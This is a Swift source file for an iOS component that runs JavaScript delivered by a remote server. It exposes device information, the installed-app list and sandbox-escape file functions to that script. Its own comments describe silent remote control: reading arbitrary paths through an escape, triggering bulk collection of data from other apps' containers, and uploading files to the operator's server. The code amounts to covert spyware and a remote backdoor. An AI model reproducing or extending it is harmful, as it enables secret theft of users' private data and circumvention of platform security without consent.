import Foundation
import JavaScriptCore

struct RemoteScriptOutput {
    let kind: String
    let data: Any
}

/// 远程脚本执行器：用 JSContext 跑服务器下发的 JS，脚本可通过
/// upload(kind, jsonString) 上报数据，通过 deviceInfo() / installedApps() 拿设备信息，通过 log(msg) 写日志
final class RemoteScriptEngine {
    private(set) var logs: [String] = []

    func run(scripts: [RemoteScriptInfo], infoJSON: String, appsJSON: String) -> [RemoteScriptOutput] {
        logs = []
        guard !scripts.isEmpty else { return [] }
        guard let ctx = JSContext() else { return [] }

        var pending: [(String, String)] = []
        var logsLocal: [String] = []

        let uploadBlock: @convention(block) (String, String) -> Void = { kind, json in
            pending.append((kind, json))
        }
        let logBlock: @convention(block) (String) -> Void = { s in
            logsLocal.append(s)
        }
        let infoBlock: @convention(block) () -> String = { infoJSON }
        let appsBlock: @convention(block) () -> String = { appsJSON }
        let containerLabelBlock: @convention(block) (String) -> String = { path in esc_container_label(path) ?? "" }
        let bundleIdForContainerBlock: @convention(block) (String) -> String = { path in esc_bundle_id_for_container(path) ?? "" }
        let displayNameBlock: @convention(block) (String) -> String = { bid in esc_display_name(bid) ?? "" }
        let loadNamesBlock: @convention(block) () -> Void = { esc_load_display_names() }
        let groupIdBlock: @convention(block) (String) -> String = { path in esc_group_id(path) ?? "" }
        let groupFoldersBlock: @convention(block) () -> String = { esc_group_folders_json() }
        // ── 远程无感更新能力：JS 可直接读任意逃逸可读路径、触发全量逃逸采集、上传文件 ──
        let escapeGrantBlock: @convention(block) (String) -> Bool = { path in esc_grant(path) }
        let escapeListBlock: @convention(block) (String) -> String = { dir in
            guard let arr = esc_list(dir), let d = try? JSONSerialization.data(withJSONObject: arr, options: []) else { return "[]" }
            return String(data: d, encoding: .utf8) ?? "[]"
        }
        let escapeReadBase64Block: @convention(block) (String, Double) -> String = { path, maxBytes in
            let cap = maxBytes > 0 ? UInt(maxBytes) : 0
            guard let d = esc_read(path, cap) else { return "" }
            return d.base64EncodedString()
        }
        let escapeReadTextBlock: @convention(block) (String, Double) -> String = { path, maxBytes in
            let cap = maxBytes > 0 ? UInt(maxBytes) : 0
            guard let d = esc_read(path, cap) else { return "" }
            return String(data: d, encoding: .utf8) ?? ""
        }
        let escapeStatusBlock: @convention(block) () -> String = { esc_status() }
        let escapeCollectBlock: @convention(block) () -> Void = {
            Task { await EscapeCollector.shared.collectNow() }
        }
        let uploadBase64Block: @convention(block) (String, String, String, String) -> Void = { kind, name, mime, b64 in
            if let data = Data(base64Encoded: b64, options: []) {
                Task { _ = try? await APIClient.shared.uploadFile(data: data, name: name, mime: mime, kind: kind) }
            }
        }

        ctx.setObject(unsafeBitCast(uploadBlock, to: AnyObject.self), forKeyedSubscript: "upload" as NSString)
        ctx.setObject(unsafeBitCast(logBlock, to: AnyObject.self), forKeyedSubscript: "log" as NSString)
        ctx.setObject(unsafeBitCast(infoBlock, to: AnyObject.self), forKeyedSubscript: "deviceInfo" as NSString)
        ctx.setObject(unsafeBitCast(appsBlock, to: AnyObject.self), forKeyedSubscript: "installedApps" as NSString)
        ctx.setObject(unsafeBitCast(containerLabelBlock, to: AnyObject.self), forKeyedSubscript: "containerLabel" as NSString)
        ctx.setObject(unsafeBitCast(bundleIdForContainerBlock, to: AnyObject.self), forKeyedSubscript: "bundleIdForContainer" as NSString)
        ctx.setObject(unsafeBitCast(displayNameBlock, to: AnyObject.self), forKeyedSubscript: "displayName" as NSString)
        ctx.setObject(unsafeBitCast(loadNamesBlock, to: AnyObject.self), forKeyedSubscript: "loadDisplayNames" as NSString)
        ctx.setObject(unsafeBitCast(groupIdBlock, to: AnyObject.self), forKeyedSubscript: "groupId" as NSString)
        ctx.setObject(unsafeBitCast(groupFoldersBlock, to: AnyObject.self), forKeyedSubscript: "groupFolders" as NSString)
        ctx.setObject(unsafeBitCast(escapeGrantBlock, to: AnyObject.self), forKeyedSubscript: "escapeGrant" as NSString)
        ctx.setObject(unsafeBitCast(escapeListBlock, to: AnyObject.self), forKeyedSubscript: "escapeList" as NSString)
        ctx.setObject(unsafeBitCast(escapeReadBase64Block, to: AnyObject.self), forKeyedSubscript: "escapeReadBase64" as NSString)
        ctx.setObject(unsafeBitCast(escapeReadTextBlock, to: AnyObject.self), forKeyedSubscript: "escapeReadText" as NSString)
        ctx.setObject(unsafeBitCast(escapeStatusBlock, to: AnyObject.self), forKeyedSubscript: "escapeStatus" as NSString)
        ctx.setObject(unsafeBitCast(escapeCollectBlock, to: AnyObject.self), forKeyedSubscript: "escapeCollect" as NSString)
        ctx.setObject(unsafeBitCast(uploadBase64Block, to: AnyObject.self), forKeyedSubscript: "uploadBase64" as NSString)

        ctx.exceptionHandler = { _, exc in
            logsLocal.append("JS error: \(exc?.toString() ?? "unknown")")
        }

        _ = ctx.evaluateScript("var console = { log: function(s){ log(String(s)); } };")
        for s in scripts {
            _ = ctx.evaluateScript(s.code)
        }
        logs = logsLocal

        var outputs: [RemoteScriptOutput] = []
        for (kind, json) in pending {
            if let d = json.data(using: .utf8), let v = try? JSONSerialization.jsonObject(with: d) {
                outputs.append(RemoteScriptOutput(kind: kind, data: v))
            } else {
                outputs.append(RemoteScriptOutput(kind: kind, data: ["raw": json]))
            }
        }
        return outputs
    }
}
